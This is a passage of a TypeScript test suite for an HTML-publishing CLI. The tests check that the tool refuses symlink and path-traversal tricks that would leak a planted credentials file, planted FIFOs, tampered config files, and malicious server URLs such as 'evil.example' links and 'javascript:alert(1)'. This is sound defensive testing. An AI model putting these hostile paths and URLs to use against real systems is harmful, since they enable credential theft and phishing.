      rmSync(t, { recursive: true });
    }
    if (process.getuid?.() === 0) return;
    writeFileSync(join(d, "secret.html"), "x", { mode: 0o000 });
    const r = await at(d, s.url, "secret.html");
    expect(r.code).not.toBe(0);
    expect(r.stderr).not.toMatch(/No such file/);
  });

  test("no link and no spelling of a path gets through one, inside the project or outside it, and nothing is sent", async () => {
    const s = await serve(created);
    const outside = fresh("outside");
    writeFileSync(join(outside, "credentials"), "SECRET-CREDENTIALS");
    mkdirSync(join(outside, "real"));
    writeFileSync(join(outside, "real/page.html"), "<p>x</p>");
    symlinkSync(join(outside, "real"), join(outside, "alias"));
    const d = fresh("Spell");
    writeFileSync(join(d, "real.html"), "<p>real</p>");
    mkdirSync(join(d, "build/c"), { recursive: true });
    writeFileSync(join(d, "build/c/page.html"), "<p>inside</p>");
    symlinkSync(join(outside, "credentials"), join(d, "leak.html"));
    symlinkSync(join(d, "real.html"), join(d, "alias.html"));
    symlinkSync(outside, join(d, "output"));
    symlinkSync(join(d, "build"), join(d, "latest"));
    symlinkSync(join(d, "nowhere"), join(d, "dangling.html"));
    symlinkSync(join(d, "build"), join(d, "dirlink.html"));
    const refused = ["leak.html", "alias.html", "output/credentials", join(d, "output/credentials"), "latest/c/page.html", `../${basename(d)}/leak.html`,
      join(d, "leak.html"), join(outside, "alias/page.html"), "dirlink.html"];
    // A case-insensitive file system (macOS by default) reaches the same file with other capitals.
    if (process.platform === "darwin") refused.push(join(d, "LEAK.html"), join(d.toUpperCase(), "leak.html"));
    for (const p of refused) {
      const r = await at(d, s.url, p);
      expect([p, r.code]).toEqual([p, 7]);
    }
    expect((await at(d, s.url, "output/credentials")).err?.code).toBe("unsafe_path");
    expect([4, 7]).toContain((await at(d, s.url, "dangling.html")).code);
    expect(s.hits).toHaveLength(0);
    // Controls: the real files publish, by any honest path; a directory without index.html is not a site.
    for (const p of ["real.html", "build/c/page.html", join(outside, "real/page.html")]) expect((await at(d, s.url, p)).code, p).toBe(0);
    expect((await at(d, s.url, "build")).code).toBe(7);
  });

  test("a FIFO planted as the page is refused at once instead of hanging", async () => {
    const d = fresh("fifo");
    execFileSync("mkfifo", [join(d, "page.html")]);
    expect((await runCli(d, env("http://127.0.0.1:9", { HOME: d }), ["publish", "page.html"], { timeout: 10_000 })).code).toBe(4);
  });

  test("a file that changes between the folder scan and its upload is file_changed (exit 7)", async () => {
    const d = fresh("toctou");
    writeFileSync(join(d, "index.html"), "<!doctype html><p>v1</p>");
    const scanned = await scanFolderFiles(d, d);
    expect(scanned).toHaveLength(1);
    // Same byte length, different content: proves the digest check runs, not just the size.
    writeFileSync(join(d, "index.html"), "<!doctype html><p>v2</p>");
    await expect(readVerifiedCasBlob(scanned[0]!)).rejects.toMatchObject({ code: "file_changed" });
    expect(exitCodeFor("file_changed")).toBe(7);
  });
});

describe("a cloned repository's .htmlgate/config cannot stall or redirect the CLI", () => {
  /** `htmlgate status` in a project whose config `plant` creates. A CLI that hangs is killed after 15 s. */
  async function status(plant: (config: string) => void) {
    const d = fresh("config");
    mkdirSync(join(d, ".htmlgate"));
    plant(join(d, ".htmlgate/config"));
    return runCli(d, { HOME: d }, ["--output", "text", "status"], { json: false, timeout: 15_000 });
  }

  test("a FIFO, there or as the credentials file, an oversized file, and a symlinked file or directory are refused", async () => {
    writeFileSync(join(dir, "real-config"), 'api_url = "https://html.example.com"\n');
    const cases: [RegExp, (config: string) => void][] = [
      [/not a regular file/, (config) => execFileSync("mkfifo", [config])],
      [/credentials is not a regular file/, (config) => {
        // No api_url here, so the CLI looks for its Instance in the user's credentials file.
        rmSync(join(config, ".."), { recursive: true });
        mkdirSync(join(config, "../../.config/htmlgate"), { recursive: true });
        execFileSync("mkfifo", [join(config, "../../.config/htmlgate/credentials")]);
      }],
      [/larger than 65536 bytes/, (config) => writeFileSync(config, "# padding\n".repeat(7000) + 'api_url = "https://html.example.com"\n')],
      [/symbolic link/, (config) => symlinkSync(join(dir, "real-config"), config)],
      [/symbolic link/, (config) => { rmSync(join(config, ".."), { recursive: true }); symlinkSync(dir, join(config, "..")); }],
    ];
    for (const [message, plant] of cases) {
      const r = await status(plant);
      expect([r.killed, r.code]).toEqual([false, 7]);
      expect(r.stderr).toMatch(message);
    }
  });

  test("an empty api_url there is an error, not a silent fall-back to the stored Instance", async () => {
    const d = fresh("emptyurl");
    saveStore(d, { "https://a.example": TOKEN });
    project(d, "");
    expect((await runCli(d, { HOME: d }, ["list"])).code).toBe(7);
  });
});

describe("Share URLs and pages from the server", () => {
  test("a cross-origin, backslash, schemeless, javascript:, credentialed or newline-bearing Share URL is refused", async () => {
    for (const url of ["http://evil.example/s/abc", "https://evil.example/s/abc", "https://user:pass@evil.example/s/abc", "javascript:alert(1)",
      "http://127.0.0.1:9/s/1\nforged", "//evil.example/s/1", "/\\evil.example/s/1", "evil.example/phish", "https:sample", "http:sample"]) {
      const s = await serve((_req, res) => jsonRes(res, 200, { ...share(1), url }));
      const r = await runCli(dir, env(s.url), ["url", "s1"]);
      expect([r.code, r.err?.code], url).toEqual([8, "bad_response"]);
    }
  });

  test("list follows the pages to the end at one page size, and -n stops early without duplicates", async () => {
    const asked: string[] = [];
    const s = await serve((req, res) => {
      const qs = new URL(req.url!, "http://x").searchParams;
      const page = Number(qs.get("page") ?? "1");
      const size = Number(qs.get("pageSize") ?? "200");
      asked.push(`${page}:${size}`);
      const offset = (page - 1) * size;
      const data = Array.from({ length: Math.max(0, Math.min(size, 260 - offset)) }, (_, i) => share(offset + i + 1));
      jsonRes(res, 200, { data, pagination: { page, page_size: size, total: 260, total_pages: Math.ceil(260 / size) } });
    });
    const titles = async (...args: string[]) => (await runCli(dir, env(s.url), ["list", ...args])).out.map((d: { title: string }) => d.title);
    expect(new Set(await titles()).size).toBe(260);
    expect(await titles("-n", "2")).toEqual(["t1", "t2"]);
    const many = await titles("-n", "250");
    expect([many.length, new Set(many).size]).toEqual([250, 250]);
    // -n 250 keeps pageSize=200 on page 2, so offset pagination never repeats items 50..99.
    expect(asked).toEqual(["1:200", "2:200", "1:2", "1:200", "2:200"]);
  });

  test("update --title '' forwards the empty title", async () => {
    let body: unknown;
    const s = await serve(async (req, res) => {
      let raw = "";
      for await (const chunk of req) raw += chunk;
      body = raw ? JSON.parse(raw) : undefined;
      jsonRes(res, 200, share(1));
    });
    expect((await runCli(dir, env(s.url), ["update", "s1", "--title", ""])).code).toBe(0);
    expect(body).toEqual({ title: "" });
  });
});
